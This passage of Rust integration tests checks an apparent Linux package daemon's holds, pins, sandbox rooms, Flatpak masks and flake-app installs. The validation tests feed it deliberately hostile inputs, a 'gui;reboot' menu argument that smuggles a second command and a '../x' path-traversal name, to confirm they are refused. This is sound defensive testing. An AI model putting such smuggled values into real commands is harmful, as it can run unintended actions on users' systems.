    assert_eq!(locked_rev(&s), NEW, "everything else updated");
    assert_eq!(rebuild_count(&s), before + 2, "tried, then held and built");
    let held = gm_core::versions::parse_held(
        std::fs::read_to_string(s.dir.join("config/apps-held.json"))
            .ok()
            .as_deref(),
    );
    let h = &held["orca-slicer"];
    assert_eq!(
        (h.rev.as_str(), h.nar_hash.as_str()),
        ("uold", "sha256-uold"),
        "the revision this computer built it from"
    );
    assert!(h.why.contains("orca-slicer-2.5.3"), "{}", h.why);
    assert_eq!(held.len(), 1, "only that app");

    // Next week: the rolling revision moved and the app builds again.
    const NEWER: &str = "ccccccc3333333333333333333333333333333333";
    std::fs::write(s.dir.join("state/next-lock"), rolling_lock(NEWER, "unewer")).unwrap();
    std::fs::write(s.dir.join("state/latest-fixed"), "").unwrap();
    let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(!o.message.contains("stays at"), "{}", o.message);
    assert!(
        !s.dir.join("config/apps-held.json").exists(),
        "taken out once it builds"
    );

    // Held again: an update whose rolling revision didn't move keeps the
    // hold without trying again.
    std::fs::remove_file(s.dir.join("state/latest-fixed")).unwrap();
    const NEXT: &str = "ddddddd4444444444444444444444444444444444";
    std::fs::write(s.dir.join("state/next-lock"), rolling_lock(NEXT, "unewest")).unwrap();
    let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.dir.join("config/apps-held.json").exists());
    let n = rebuild_count(&s);
    const LAST: &str = "eeeeeee5555555555555555555555555555555555";
    std::fs::write(s.dir.join("state/next-lock"), rolling_lock(LAST, "unewest")).unwrap();
    let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(rebuild_count(&s), n + 1, "one build, already held");

    // Switched to stable, it needs no hold.
    let o = s.with(async |c| {
        c.set_channels(&[("orca-slicer".into(), Channel::Stable)], true, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert!(!s.dir.join("config/apps-held.json").exists());
}

#[test]
fn a_failure_that_isnt_a_latest_apps_stays_a_failure() {
    let s = Setup::new("m41-not-held");
    std::fs::write(s.dir.join("config/flake.lock"), rolling_lock(OLD, "uold")).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), rolling_lock(NEW, "unew")).unwrap();
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", Channel::Latest, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(!o.ok, "{}", o.message);
    assert_eq!(locked_rev(&s), OLD, "put back");
    assert!(!s.dir.join("config/apps-held.json").exists());
}

#[test]
fn the_prepare_holds_a_latest_app_and_update_now_starts_from_it() {
    let s = Setup::new("m41-prepare");
    std::fs::write(s.dir.join("config/flake.lock"), rolling_lock(OLD, "uold")).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), rolling_lock(NEW, "unew")).unwrap();
    std::fs::write(s.dir.join("state/latest-fixed"), "").unwrap();
    let o = s.with(async |c| {
        c.install_nixpkgs("orca-slicer", "", Channel::Latest, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    std::fs::remove_file(s.dir.join("state/latest-fixed")).unwrap();
    // The test fake for the prepare's build fails orca-slicer the same way.
    std::fs::write(s.dir.join("state/prepare-latest"), "").unwrap();
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    let o = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(o.message.contains("orca-slicer stays at"), "{}", o.message);
    let p = prepared(&s);
    assert!(p.ok);
    assert!(p.held.contains_key("orca-slicer"));
    assert!(
        !s.dir.join("config/apps-held.json").exists(),
        "the prepare never writes the installed configuration"
    );
    let before = rebuild_count(&s);
    let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        rebuild_count(&s),
        before + 1,
        "the prepare's hold, no failed try"
    );
    assert!(s.dir.join("config/apps-held.json").exists());
}

// ---- M45: pinned Library apps ---------------------------------------------

fn pinned(s: &Setup) -> gm_core::pinned::Pinned {
    gm_core::pinned::parse(
        std::fs::read_to_string(s.dir.join("config/apps-pinned.json"))
            .ok()
            .as_deref(),
    )
}

fn pin_lock(nixpkgs: &str, unstable: &str) -> String {
    format!(
        r#"{{"nodes":{{"gimbal":{{"inputs":{{"nixpkgs":"nixpkgs","nixpkgs-unstable":"nixpkgs-unstable"}},"locked":{{"lastModified":1796417288,"narHash":"sha256-g","owner":"Kcanady21","repo":"gimbal-nix","rev":"aaaaaaa","type":"github"}},"original":{{"owner":"Kcanady21","ref":"stable","repo":"gimbal-nix","type":"github"}}}},"nixpkgs":{{"locked":{{"narHash":"sha256-n","rev":"{nixpkgs}","type":"github"}}}},"nixpkgs-unstable":{{"locked":{{"narHash":"sha256-u","rev":"{unstable}","type":"github"}}}},"root":{{"inputs":{{"gimbal":"gimbal"}}}}}},"root":"root","version":7}}"#
    )
}

#[test]
fn pinning_writes_the_pin_no_rebuild_and_beats_a_hold() {
    const NIX: &str = "1111111111111111111111111111111111111111";
    const UNSTABLE: &str = "2222222222222222222222222222222222222222";
    let s = Setup::new("m45-pin");
    std::fs::write(s.dir.join("config/flake.lock"), pin_lock(NIX, UNSTABLE)).unwrap();
    for (attr, c) in [("localsend", Channel::Latest), ("vscode", Channel::Stable)] {
        let o = s.with(async |cl| cl.install_nixpkgs(attr, "", c, |_| {}).await.unwrap());
        assert!(o.ok, "{}", o.message);
    }
    let deb = s.deb("zoom", "1.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap())
            .ok
    );
    std::fs::write(
        s.dir.join("config/apps-held.json"),
        r#"{"localsend":{"rev":"3333333333333333333333333333333333333333","narHash":"sha256-h","why":"x","name":"LocalSend","version":"1.19.0"}}"#,
    )
    .unwrap();
    let before = rebuild_count(&s);
    let o = s.with(async |c| {
        c.set_pinned(
            &[
                ("localsend".into(), true),
                ("vscode".into(), true),
                ("zoom".into(), true),
            ],
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(rebuild_count(&s), before, "pinning causes no rebuild");
    let p = pinned(&s);
    let l = &p["localsend"];
    assert_eq!(
        (l.rev.as_str(), l.nar_hash.as_str(), l.version.as_str()),
        (
            "3333333333333333333333333333333333333333",
            "sha256-h",
            "1.19.0"
        ),
        "a held app pins the held revision it was already running, not the set the hold avoided"
    );
    let v = &p["vscode"];
    assert_eq!(
        (v.rev.as_str(), v.nar_hash.as_str(), v.version.as_str()),
        (NIX, "sha256-n", "1.95.3"),
        "a stable app pins Gimbal OS's nixpkgs"
    );
    let z = &p["zoom"];
    assert_eq!(
        (z.rev.as_str(), z.nar_hash.as_str(), z.version.as_str()),
        ("", "", "1.0"),
        "a .deb keeps a marker entry"
    );
    let held = std::fs::read_to_string(s.dir.join("config/apps-held.json")).unwrap_or_default();
    assert!(!held.contains("localsend"), "a pin beats a hold: {held}");
    // Unpinning removes only that entry.
    let o = s.with(async |c| {
        c.set_pinned(&[("vscode".into(), false)], |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let p = pinned(&s);
    assert!(!p.contains_key("vscode") && p.contains_key("localsend"));
    // An app that isn't installed is refused.
    let o = s.with(async |c| {
        c.set_pinned(&[("nothing".into(), true)], |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
}

/// M51: rooms are saved without a rebuild, all of a call's changes or
/// none, and go with a removed app.
#[test]
fn rooms_are_saved_checked_and_forgotten() {
    use gm_core::rooms::{Change, Mode, Rooms};
    use std::os::unix::fs::PermissionsExt;
    let s = Setup::new("m51-rooms");
    let deb = s.deb("zoom", "1.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap())
            .ok
    );
    let path = s.dir.join("state/rooms.json");
    let rooms = || Rooms::parse(std::fs::read_to_string(&path).ok().as_deref()).unwrap();
    let before = rebuild_count(&s);
    let mode = |app: &str, mode| Change::Mode {
        app: app.into(),
        mode,
    };
    let allow = |app: &str, what: &str| Change::Allow {
        app: app.into(),
        what: what.into(),
    };
    let set = |c: &[Change]| s.with(async |cl| cl.set_rooms(c, |_| {}).await.unwrap());
    let o = set(&[
        allow("zoom", ".ssh"),
        mode("zoom", Mode::On),
        mode("other", Mode::Off),
    ]);
    assert!(o.ok, "{}", o.message);
    assert_eq!(rebuild_count(&s), before, "no rebuild");
    assert_eq!(rooms().mode("zoom"), Mode::On);
    assert!(rooms().allows("zoom", ".ssh"));
    let m = std::fs::metadata(&path).unwrap().permissions().mode();
    assert_eq!(m & 0o777, 0o644, "everyone reads it");
    // One bad change: none of them counts.
    for bad in [
        vec![mode("zoom", Mode::Off), allow("zoom", "Documents")],
        vec![mode("zoom", Mode::Off), mode("../x", Mode::Off)],
        vec![Change::Default { mode: Mode::Off }],
        vec![],
    ] {
        assert!(!set(&bad).ok, "{bad:?}");
        assert_eq!(rooms().mode("zoom"), Mode::On);
    }
    // Unreadable: left alone, not replaced by an empty one.
    std::fs::write(&path, "not json").unwrap();
    assert!(!set(&[mode("zoom", Mode::Off)]).ok);
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "not json");
    std::fs::remove_file(&path).unwrap();
    assert!(set(&[mode("zoom", Mode::Off), mode("other", Mode::Off)]).ok);
    assert!(s.with(async |c| c.remove("zoom", |_| {}).await.unwrap()).ok);
    assert!(!rooms().apps.contains_key("zoom") && rooms().apps.contains_key("other"));
}

#[test]
fn pinning_pins_every_app_it_can_and_names_the_ones_it_couldnt() {
    const NIX: &str = "1111111111111111111111111111111111111111";
    const UNSTABLE: &str = "2222222222222222222222222222222222222222";
    let s = Setup::new("m45-pin-partial");
    std::fs::write(s.dir.join("config/flake.lock"), pin_lock(NIX, UNSTABLE)).unwrap();
    let o = s.with(async |cl| {
        cl.install_nixpkgs("vscode", "", Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let o = s.with(async |cl| {
        cl.install_recipe("docker", "", Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let deb = s.deb("zoom", "1.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap())
            .ok
    );
    let before = rebuild_count(&s);
    let reply = s.with(async |c| {
        c.set_pinned_report(
            &[
                ("vscode".into(), true),
                ("docker".into(), true),
                ("zoom".into(), true),
            ],
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(reply.outcome.ok, "{}", reply.outcome.message);
    assert_eq!(reply.failed.len(), 1, "{:?}", reply.failed);
    assert_eq!(reply.failed[0].0, "docker");
    assert!(
        reply.failed[0].1.contains("doesn't name the package set"),
        "{}",
        reply.failed[0].1
    );
    assert!(
        reply.outcome.message.contains("Couldn't pin Docker"),
        "{}",
        reply.outcome.message
    );
    let p = pinned(&s);
    assert!(p.contains_key("vscode") && p.contains_key("zoom"));
    assert!(!p.contains_key("docker"), "the failed one isn't pinned");
    assert_eq!(rebuild_count(&s), before, "still no rebuild");
}

#[test]
fn system_flatpak_masks_go_through_gimbald_and_only_change_what_differs() {
    let s = Setup::new("m45-mask-flatpak");
    let fp = s.dir.join("flatpak");
    gm_system::flatpak::testing::install(&fp);
    let calls = || std::fs::read_to_string(fp.join("calls.log")).unwrap_or_default();
    let reply = s.with(async |c| {
        c.set_pinned_actions(&[("org.example.App".into(), "mask-flatpak".into())], |_| {})
            .await
            .unwrap()
    });
    assert!(reply.outcome.ok, "{}", reply.outcome.message);
    assert!(reply.failed.is_empty());
    assert!(fp.join("masks-system/org.example.App").exists());
    let log = calls();
    assert!(
        log.lines().any(|l| l == "mask --system org.example.App"),
        "{log}"
    );
    // Already masked: the next call lists the masks and changes nothing.
    let log_before = log
        .lines()
        .filter(|l| *l == "mask --system org.example.App")
        .count();
    let reply = s.with(async |c| {
        c.set_pinned_actions(&[("org.example.App".into(), "mask-flatpak".into())], |_| {})
            .await
            .unwrap()
    });
    assert!(reply.outcome.ok);
    let log = calls();
    assert_eq!(
        log.lines()
            .filter(|l| *l == "mask --system org.example.App")
            .count(),
        log_before,
        "already masked: no second mask command: {log}"
    );
    // An unmask runs --remove, and a failure is reported per app while the
    // other entries still go through.
    let reply = s.with(async |c| {
        c.set_pinned_actions(
            &[("org.example.App".into(), "unmask-flatpak".into())],
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(reply.outcome.ok, "{}", reply.outcome.message);
    assert!(!fp.join("masks-system/org.example.App").exists());
    assert!(
        calls()
            .lines()
            .any(|l| l == "mask --remove --system org.example.App")
    );
    std::fs::write(fp.join("fail-mask"), "").unwrap();
    let reply = s.with(async |c| {
        c.set_pinned_actions(&[("org.example.App".into(), "mask-flatpak".into())], |_| {})
            .await
            .unwrap()
    });
    assert!(!reply.outcome.ok, "all failed says so");
    assert_eq!(reply.failed.len(), 1);
    assert_eq!(reply.failed[0].0, "org.example.App");
    assert!(
        reply.failed[0].1.contains("mask failed"),
        "{}",
        reply.failed[0].1
    );
    // Nothing pinned in apps-pinned.json: Flatpaks pin by their mask.
    assert!(pinned(&s).is_empty());
}

fn pin_lock_all(nixpkgs: &str, unstable: &str, docker: &str) -> String {
    format!(
        r#"{{"nodes":{{"gimbal":{{"inputs":{{"nixpkgs":"nixpkgs","nixpkgs-unstable":"nixpkgs-unstable","nixpkgs-docker":"nixpkgs-docker","nixpkgs-tailscale":"nixpkgs-tailscale","nixpkgs-r":"nixpkgs-r"}},"locked":{{"lastModified":1796417288,"narHash":"sha256-g","owner":"Kcanady21","repo":"gimbal-nix","rev":"{nixpkgs}","type":"github"}},"original":{{"owner":"Kcanady21","ref":"stable","repo":"gimbal-nix","type":"github"}}}},"nixpkgs":{{"locked":{{"narHash":"sha256-n","rev":"{nixpkgs}","type":"github"}}}},"nixpkgs-unstable":{{"locked":{{"narHash":"sha256-u","rev":"{unstable}","type":"github"}}}},"nixpkgs-docker":{{"locked":{{"narHash":"sha256-d","rev":"{docker}","type":"github"}}}},"nixpkgs-tailscale":{{"locked":{{"narHash":"sha256-t","rev":"{unstable}","type":"github"}}}},"nixpkgs-r":{{"locked":{{"narHash":"sha256-r","rev":"{unstable}","type":"github"}}}},"root":{{"inputs":{{"gimbal":"gimbal"}}}}}},"root":"root","version":7}}"#
    )
}

/// M45 F6, on this machine with the test gimbald and scratch dirs (a
/// stand-in for the build VM): every kind pins with no rebuild and no
/// download; moving the lock and Update now leaves pinned entries alone;
/// per-app Update keeps each pinned at its new version.
#[test]
fn f6_pin_every_kind_no_rebuild_move_lock_and_update_each_one() {
    const NIX: &str = "1111111111111111111111111111111111111111";
    const UNSTABLE: &str = "2222222222222222222222222222222222222222";
    const UNEW: &str = "4444444444444444444444444444444444444444";
    const HASH: &str = "sha256-BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=";
    let s = Setup::new("m45-f6-on-machine");
    let fp = s.dir.join("flatpak");
    gm_system::flatpak::testing::install(&fp);
    std::fs::write(
        s.dir.join("config/flake.lock"),
        pin_lock_all(NIX, UNSTABLE, UNSTABLE),
    )
    .unwrap();
    // Store NixOS apps: one "latest", one "stable"; Docker; .deb; AppImage.
    for (attr, c) in [("localsend", Channel::Latest), ("vscode", Channel::Stable)] {
        let o = s.with(async |cl| cl.install_nixpkgs(attr, "", c, |_| {}).await.unwrap());
        assert!(o.ok, "{}", o.message);
    }
    let o = s.with(async |cl| {
        cl.install_recipe("docker", "", Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let deb = s.deb("zoom", "1.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap())
            .ok
    );
    let image = s.appimage("notes", "Notes", "1.0", 2);
    assert!(
        s.with(async |c| c.install_appimage(&image, "", |_| {}).await.unwrap())
            .ok
    );
    let before_rebuilds = rebuild_count(&s);
    let before_apps = s.apps();
    let before_root = |id: &str| s.root(id);
    let before_roots = [before_root("zoom"), before_root("notes")];
    let before_versions: Vec<(&str, String)> = vec![
        (
            "localsend",
            before_apps.nix("localsend").unwrap().version.clone(),
        ),
        ("vscode", before_apps.nix("vscode").unwrap().version.clone()),
        ("docker", String::new()),
        ("zoom", before_apps.deb("zoom").unwrap().version.clone()),
        (
            "notes",
            before_apps.appimage("notes").unwrap().version.clone(),
        ),
    ];
    // Pin every system kind and the system Flatpak.
    let reply = s.with(async |c| {
        c.set_pinned_report(
            &[
                ("localsend".into(), true),
                ("vscode".into(), true),
                ("docker".into(), true),
                ("zoom".into(), true),
                ("notes".into(), true),
            ],
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(reply.outcome.ok, "{}", reply.outcome.message);
    assert!(reply.failed.is_empty(), "{:?}", reply.failed);
    let fp_reply = s.with(async |c| {
        c.set_pinned_actions(
            &[("org.example.Flatpak".into(), "mask-flatpak".into())],
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(fp_reply.outcome.ok, "{}", fp_reply.outcome.message);
    assert_eq!(
        rebuild_count(&s),
        before_rebuilds,
        "pinning causes no rebuild"
    );
    let after_apps = s.apps();
    assert_eq!(
        after_apps.nix("localsend").unwrap().version,
        before_versions[0].1.as_str()
    );
    assert_eq!(
        after_apps.nix("vscode").unwrap().version,
        before_versions[1].1.as_str()
    );
    assert_eq!(
        after_apps.deb("zoom").unwrap().version,
        before_versions[3].1.as_str()
    );
    assert_eq!(
        after_apps.appimage("notes").unwrap().version,
        before_versions[4].1.as_str()
    );
    assert_eq!(
        [before_root("zoom"), before_root("notes")],
        before_roots,
        "the .deb and AppImage store roots didn't change"
    );
    let p = pinned(&s);
    println!("F6 pinned on this machine:");
    for (id, version) in &before_versions {
        let e = &p[*id];
        println!(
            "  {id}: version {version} ({}) -> pinned rev {} version {}",
            if e.rev.is_empty() { "marker" } else { "set" },
            if e.rev.is_empty() { "(none)" } else { &e.rev },
            e.version
        );
    }
    assert_eq!(p["localsend"].rev, UNSTABLE);
    assert_eq!(p["vscode"].rev, NIX);
    assert_eq!(p["docker"].rev, UNSTABLE);
    assert!(p["zoom"].rev.is_empty() && p["notes"].rev.is_empty());
    assert!(fp.join("masks-system/org.example.Flatpak").exists());
    println!(
        "  Flatpak org.example.Flatpak: masked system (calls: {})",
        std::fs::read_to_string(fp.join("calls.log"))
            .unwrap_or_default()
            .lines()
            .filter(|l| l.starts_with("mask"))
            .collect::<Vec<_>>()
            .join("; ")
    );
    // Move the package sets and run Update now: pinned entries stay as they
    // were; the lock moves.
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), pin_lock_all(NEW, UNEW, UNEW)).unwrap();
    let pinned_before = std::fs::read_to_string(s.dir.join("config/apps-pinned.json")).unwrap();
    let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(locked_rev(&s), NEW, "the lock moved");
    assert_eq!(
        std::fs::read_to_string(s.dir.join("config/apps-pinned.json")).unwrap(),
        pinned_before,
        "the pinned entries didn't move"
    );
    println!(
        "F6 Update now with moved lock {}: pinned entries unchanged ({} pinned); unpinned apps have no entry",
        &locked_rev(&s)[..7],
        pinned(&s).len()
    );
    // Per-app Update on a NixOS app and a recipe: rebuilds, stays pinned.
    let o = s.with(async |c| {
        c.update_pinned("vscode", UNEW, HASH, "1.99.0", |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(pinned(&s)["vscode"].version, "1.99.0");
    assert_eq!(s.apps().nix("vscode").unwrap().version, "1.99.0");
    let o = s.with(async |c| {
        c.update_pinned("docker", UNEW, HASH, "30.0.0", |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(pinned(&s)["docker"].version, "30.0.0");
    // Per-app Update on .deb and AppImage through the usual jobs: the marker
    // version follows and the app stays pinned.
    let deb2 = s.deb("zoom", "2.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&deb2, "", |_| {}).await.unwrap())
            .ok
    );
    let image2 = s.appimage("notes", "Notes", "1.1", 2);
    assert!(
        s.with(async |c| c.install_appimage(&image2, "", |_| {}).await.unwrap())
            .ok
    );
    let p = pinned(&s);
    assert_eq!(p["zoom"].version, "2.0");
    assert_eq!(p["notes"].version, "1.1");
    assert!(p["vscode"].version == "1.99.0" && p["docker"].version == "30.0.0");
    println!(
        "F6 per-app updates stayed pinned: vscode {}, docker {}, zoom {}, notes {}",
        p["vscode"].version, p["docker"].version, p["zoom"].version, p["notes"].version
    );
}

#[test]
fn updating_a_pinned_app_rewrites_its_entry_rebuilds_and_puts_it_back_on_failure() {
    const UOLD: &str = "2222222222222222222222222222222222222222";
    const UNEW: &str = "4444444444444444444444444444444444444444";
    const HASH: &str = "sha256-BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=";
    let s = Setup::new("m45-update-pin");
    std::fs::write(
        s.dir.join("config/flake.lock"),
        pin_lock("1111111111111111111111111111111111111111", UOLD),
    )
    .unwrap();
    let o = s.with(async |cl| {
        cl.install_nixpkgs("localsend", "", Channel::Latest, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok);
    let o = s.with(async |c| {
        c.set_pinned(&[("localsend".into(), true)], |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok);
    let before = rebuild_count(&s);
    let o = s.with(async |c| {
        c.update_pinned("localsend", UNEW, HASH, "2.0.0", |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert!(o.message.contains("still pinned"), "{}", o.message);
    assert_eq!(rebuild_count(&s), before + 1);
    let p = pinned(&s);
    assert_eq!(
        (p["localsend"].rev.as_str(), p["localsend"].version.as_str()),
        (UNEW, "2.0.0")
    );
    assert_eq!(s.apps().nix("localsend").unwrap().version, "2.0.0");
    // A made-up revision/hash is refused before any build.
    let o = s.with(async |c| {
        c.update_pinned("localsend", "not-a-rev", "nope", "3.0.0", |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert_eq!(rebuild_count(&s), before + 1);
    // A failed build puts the old entry and version back.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let o = s.with(async |c| {
        c.update_pinned(
            "localsend",
            "5555555555555555555555555555555555555555",
            HASH,
            "3.0.0",
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(!o.ok, "{}", o.message);
    let p = pinned(&s);
    assert_eq!(
        (p["localsend"].rev.as_str(), p["localsend"].version.as_str()),
        (UNEW, "2.0.0")
    );
    assert_eq!(s.apps().nix("localsend").unwrap().version, "2.0.0");
}

#[test]
fn a_pinned_app_is_left_out_of_the_staged_merge() {
    let s = updating("m45-staged-pinned");
    std::fs::write(s.dir.join("state/remote-rev"), OLD).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), lock(OLD, "nixold")).unwrap();
    let deb = s.deb("zoom", "1.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap())
            .ok
    );
    let image = s.appimage("notes", "Notes", "1.0", 2);
    assert!(
        s.with(async |c| c.install_appimage(&image, "", |_| {}).await.unwrap())
            .ok
    );
    let files = vec![
        (
            s.deb("zoom", "2.0", "amd64"),
            "deb".to_string(),
            "https://zoom.us/zoom.deb".to_string(),
        ),
        (
            s.appimage("notes", "Notes", "1.1", 2),
            "appimage".into(),
            String::new(),
        ),
    ];
    let out = s.with(async |c| c.stage_updates(&files, |_| {}).await.unwrap());
    assert!(out.ok, "{}", out.message);
    // Both pinned: nothing to prepare at all.
    let both = r#"{"zoom":{"rev":"","narHash":"","version":"1.0"},"notes":{"rev":"","narHash":"","version":"1.0"}}"#;
    std::fs::write(s.dir.join("config/apps-pinned.json"), both).unwrap();
    let out = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(out.ok);
    assert_eq!(
        out.message,
        "Gimbal OS is up to date; there is nothing to prepare."
    );
    // Only zoom pinned: the prepare builds Notes only.
    std::fs::write(
        s.dir.join("config/apps-pinned.json"),
        r#"{"zoom":{"rev":"","narHash":"","version":"1.0"}}"#,
    )
    .unwrap();
    let out = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(out.ok);
    assert!(out.message.contains("Notes 1.1"), "{}", out.message);
    let p = prepared(&s);
    assert_eq!(
        p.apps.iter().map(|a| a.id.as_str()).collect::<Vec<_>>(),
        ["notes"]
    );
    let out = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(out.ok, "{}", out.message);
    assert_eq!(s.apps().appimage("notes").unwrap().version, "1.1");
    assert_eq!(
        s.apps().deb("zoom").unwrap().version,
        "1.0",
        "pinned zoom kept"
    );
}

#[test]
fn a_watcher_sees_a_job_run_and_finish() {
    use gm_system::JobSignal;
    let s = Setup::new("watch-jobs");
    let deb = s.deb("watched-app", "1", "amd64");
    let seen: std::rc::Rc<std::cell::RefCell<Vec<JobSignal>>> = Default::default();
    let outcome = s.with(async |c| {
        let log = seen.clone();
        let subs = c.watch_jobs(move |signal| log.borrow_mut().push(signal));
        let outcome = c.install_deb(&deb, "", |_| {}).await.unwrap();
        // The signals reach the watch through the main loop.
        let start = Instant::now();
        while !seen
            .borrow()
            .iter()
            .any(|s| matches!(s, JobSignal::Finished(_)))
        {
            assert!(start.elapsed() < Duration::from_secs(10), "no Finished");
            glib::timeout_future(Duration::from_millis(20)).await;
        }
        drop(subs);
        outcome
    });
    assert!(outcome.ok, "{}", outcome.message);
    let seen = seen.borrow();
    let Some(JobSignal::Finished(id)) = seen
        .iter()
        .find(|s| matches!(s, JobSignal::Finished(_)))
        .cloned()
    else {
        unreachable!()
    };
    assert!(
        seen.contains(&JobSignal::Running(id)),
        "Running before Finished: {seen:?}"
    );
    assert!(!seen.contains(&JobSignal::Gone));
}

#[test]
fn a_watcher_hears_gimbald_go_away() {
    use gm_system::JobSignal;
    let s = Setup::activated("watch-gone", &[]);
    assert!(!s.with(async |c| c.busy().await.unwrap()));
    let gone = s.raw(async |bus| {
        let client = Client::on(bus.clone());
        let seen = std::rc::Rc::new(std::cell::Cell::new(false));
        let flag = seen.clone();
        let _subs = client.watch_jobs(move |signal| {
            if signal == JobSignal::Gone {
                flag.set(true);
            }
        });
        retire(&bus).await.unwrap();
        let start = Instant::now();
        while !seen.get() && start.elapsed() < Duration::from_secs(5) {
            glib::timeout_future(Duration::from_millis(20)).await;
        }
        seen.get()
    });
    assert!(gone, "Gone after gimbald exited");
    s.wait_exits(1, Duration::from_secs(3));
}

// ---- M49: apps from a project's own flake ---------------------------------

fn flake_app(rev: &str, when: u64) -> gm_core::apps::FlakeApp {
    gm_core::apps::FlakeApp {
        id: "flake-pengvin".into(),
        name: "PengVIn".into(),
        url: "git+https://iris.radicle.network/z2K8fticzSEZb5PF9YDFk2GHY3V3b.git".into(),
        r#ref: String::new(),
        rev: rev.into(),
        nar_hash: "sha256-8bL1LAQNq3B2I1f8jW4zVi+q2+T+by00DWG73eTKMdY=".into(),
        last_modified: when,
        attr: "pengvin".into(),
        menu: Some(gm_core::apps::FlakeMenu {
            name: "PengVIn".into(),
            program: "pengvin".into(),
            args: vec!["gui".into()],
            icon: String::new(),
        }),
        instead_of: "rad:z2K8fticzSEZb5PF9YDFk2GHY3V3b".into(),
    }
}

#[test]
fn flake_apps_are_checked_installed_staged_and_removed() {
    let s = Setup::new("flakes");
    let old = "9293224623de3e6800214d2cdaad20cc475cdb5d";
    let new = "6d2163310c9f7ae9d1e3b2e879c561ee0ae8510c";
    let ok = s.with(async |c| c.install_flake(&flake_app(old, 100), |_| {}).await.unwrap());
    assert!(ok.ok, "{}", ok.message);
    assert_eq!(
        ok.message,
        "Installed PengVIn from its project's own recipe."
    );
    assert_eq!(s.apps().flake("flake-pengvin").unwrap().rev, old);

    // Each field is checked; nothing changes when one fails.
    type Spoil = fn(&mut gm_core::apps::FlakeApp);
    let bad: [(Spoil, &str); 4] = [
        (|a| a.url = "path:/etc".into(), "only installs flakes from"),
        (|a| a.rev = "main".into(), "full commit id"),
        (|a| a.attr = "a b".into(), "package name"),
        (
            |a| a.menu.as_mut().unwrap().args = vec!["gui;reboot".into()],
            "menu entry",
        ),
    ];
    for (spoil, says) in bad {
        let mut a = flake_app(old, 100);
        a.id = "flake-other".into();
        spoil(&mut a);
        let refused = s.with(async |c| c.install_flake(&a, |_| {}).await.unwrap());
        assert!(!refused.ok);
        assert!(refused.message.contains(says), "{}", refused.message);
    }
    assert_eq!(s.apps().flakes.len(), 1);

    // D2: only a later commit of an installed app is staged.
    let earlier = flake_app(new, 50);
    let staged_none = s.with(async |c| c.stage_flakes(&[earlier], |_| {}).await.unwrap());
    assert!(!staged_none.ok, "{}", staged_none.message);
    let later = flake_app(new, 200);
    let staged_ok = s.with(async |c| c.stage_flakes(&[later], |_| {}).await.unwrap());
    assert!(staged_ok.ok, "{}", staged_ok.message);
    assert_eq!(staged(&s).flakes[0].rev, new);
    // Installing that commit by hand takes it out of the staged list.
    let by_hand = s.with(async |c| c.install_flake(&flake_app(new, 200), |_| {}).await.unwrap());
    assert!(by_hand.ok);
    assert_eq!(by_hand.message, "Updated PengVIn.");
    assert!(staged(&s).flakes.is_empty());

    let removed = s.with(async |c| c.remove("flake-pengvin", |_| {}).await.unwrap());
    assert!(removed.ok, "{}", removed.message);
    assert!(s.apps().flakes.is_empty());
}

const FLAKE_OLD: &str = "9293224623de3e6800214d2cdaad20cc475cdb5d";
